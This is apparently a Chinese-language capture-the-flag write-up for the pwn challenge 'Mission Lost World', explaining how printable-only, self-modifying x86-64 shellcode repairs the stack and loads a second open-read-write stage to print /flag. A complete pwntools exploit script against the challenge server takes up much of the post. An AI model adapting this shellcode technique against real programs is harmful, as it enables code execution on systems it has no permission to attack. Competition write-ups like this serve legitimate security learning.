---
title: "Mission Lost World｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week3，Mission Lost World 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week3"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 13
challenge: "Mission Lost World"
discipline: "Pwn"
week: "Week3"
ShowToc: true
ShowPostNavLinks: true
---

先查保护：

![Mission Lost World 解题截图 1](010999a2ba6c172a8e0a6e6826ee079a.png)

再看沙箱：

![Mission Lost World 解题截图 2](7c380683653a07396cf440ef4f6b1477.png)

只有那几个绿字对应的函数才被允许，幸运的是ORW三函数都没被禁止

再看看main函数的伪代码：

![Mission Lost World 解题截图 3](737d573c1be57cb0d7ca6d3672760f69.png)

程序先给我一块能写、能执行,地址固定在 0x41410000的内存，然后它让我输入一段字符,我的输入原样放进这块内存,最后跳过去,把我的输入当代码执行，伪代码面善的不正常，but有两个很新颖的限制：

1. 输入只能用"能打出来的字符"(ASCII 0x20~0x7e,也就是空格到 ~)。其他字节一律拒绝,直接退出
2. 跳过去执行时,栈是坏的(rsp = 0),所有通用寄存器也清零（lost_world函数干的）,只有一个 rbp 指向这块内存

这怎么办，什么叫我输入的shellcode必须可打印？这我怎么办，什么叫做我的rsp变成0了我不能用push/pop了？结合我以前在二进制群中随便说的程序自修改，欸！我想到了shellcode自修改，或者可以叫它！！超级拼装！！

所以思路分两阶段：

- 第一段(小、全可打印):现场拼出一条"读第二段"的指令,执行它,把第二段代码读进内存,然后跳过去
- 第二段(大、不受限制):它是运行时读进来的,没经过输入检查,所以可以随便写正常 shellcode,干真正的ORW

而查字节表可知我们第一阶段可用的东西有：

```python
push rbp        55        pop rax   58       pop rsp   5c
push rax        50        pop rsi   5e       pop rdi   5f       pop rdx   5a
push 0x41414141 68 41 41 41 41
xor al, 0x41    34 41     sub al, 0x41   2c 41     and al, 0x41   24 41
xor [rbp+0x41], al  30 45 41     sub [rbp+0x41], al  28 45 41
```

关键在最后两行:xor [rbp+偏移], al / sub [rbp+偏移], al 它能改内存里的字节，而它的操作码、偏移、参数全都是可打印字符

具体方法为：

1. 先用 xor al, 数字 在 al 里算出一个值
2. 再用 xor [rbp+偏移], al把这个值扔进目标位置的占位字节(我统一放 A,也就是 0x41)
3. 占位字节就被改成了我想要的坏字节(比如 syscall 的 0f、05)

而第一阶段我具体要做的事：

1. 修栈:拼出 lea rsp, [rbp+0x700] 并执行,把栈指针挪到那块内存里面。这一步之后 push/pop 全部可用
2. 拼出 syscall(0f 05) 和 jmp rax(ff e0) 两条指令。
3. 用 push 0x41; pop rax; xor al,0x41 这类组合把参数摆好,发出 read(0, 内存+0x80, 0x80),把第二段读进内存,再跳过去

第二段我们获得了真正的自由，开始ORW,我试了试发现路径是/flag不是之前那个什么/home/flag

说高兴了直接释放exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
io = remote('nc1.ctfplus.cn',13684)

#addr math:
# patch lea rsp / syscall / jmp rax into the RWX page
nop = asm('xor al, 0x41 ; xor al, 0x41')
stage1 = flat(
    asm('sub al, 0x34 ; xor byte ptr [rbp+0x41], al'),
    asm('xor al, 0x28 ; xor byte ptr [rbp+0x42], al'),
    asm('xor al, 0x40 ; sub al, 0x63 ; xor byte ptr [rbp+0x43], al'),
    asm('xor al, 0x7b ; sub byte ptr [rbp+0x44], al'),
    asm('xor al, 0x7b ; xor byte ptr [rbp+0x45], al'),
    asm('xor byte ptr [rbp+0x46], al'),
    asm('xor al, 0x73 ; sub byte ptr [rbp+0x66], al'),
    asm('xor al, 0x76 ; xor byte ptr [rbp+0x67], al'),
    asm('xor al, 0x40 ; sub al, 0x46 ; xor byte ptr [rbp+0x6e], al'),
    asm('sub al, 0x5d ; sub byte ptr [rbp+0x6f], al'),
    nop * 3,
    b'\x48' + b'A' * 6,
    asm('push 0x41 ; pop rax ; xor al, 0x41 ; push rax ; pop rdi'),
    asm('push rbp ; pop rax ; sub al, 0x41 ; sub al, 0x3f ; push rax ; pop rsi'),
    asm('push 0x41 ; pop rax ; xor al, 0x41 ; sub al, 0x41 ; sub al, 0x3f ; push rax ; pop rdx'),
    asm('push 0x41 ; pop rax ; xor al, 0x41'),
    b'AA',
    asm('push rbp ; pop rax ; sub al, 0x41 ; sub al, 0x3f'),
    b'AA',
    filler = b'B',
    length = 0x80,
)

# stage2: ORW
path = u64(b'/flag\x00'.ljust(8, b'\x00'))
orw = asm('''
mov edi, 0 ; mov esi, 1 ; mov eax, 33 ; syscall
mov rbx, %d ; push rbx ; mov rdi, rsp ; xor esi, esi ; xor edx, edx ; mov eax, 2 ; syscall
mov edi, eax ; mov rsi, rsp ; mov edx, 0x100 ; xor eax, eax ; syscall
mov edx, eax ; mov edi, 1 ; mov eax, 1 ; syscall
''' % path)
stage2 = flat(orw, filler = b'B', length = 0x80)

#go:
io.send(stage1)
io.send(stage2)
io.interactive()
```

力竭了，但是真好玩，但是不想玩第二次了放过小登吧…
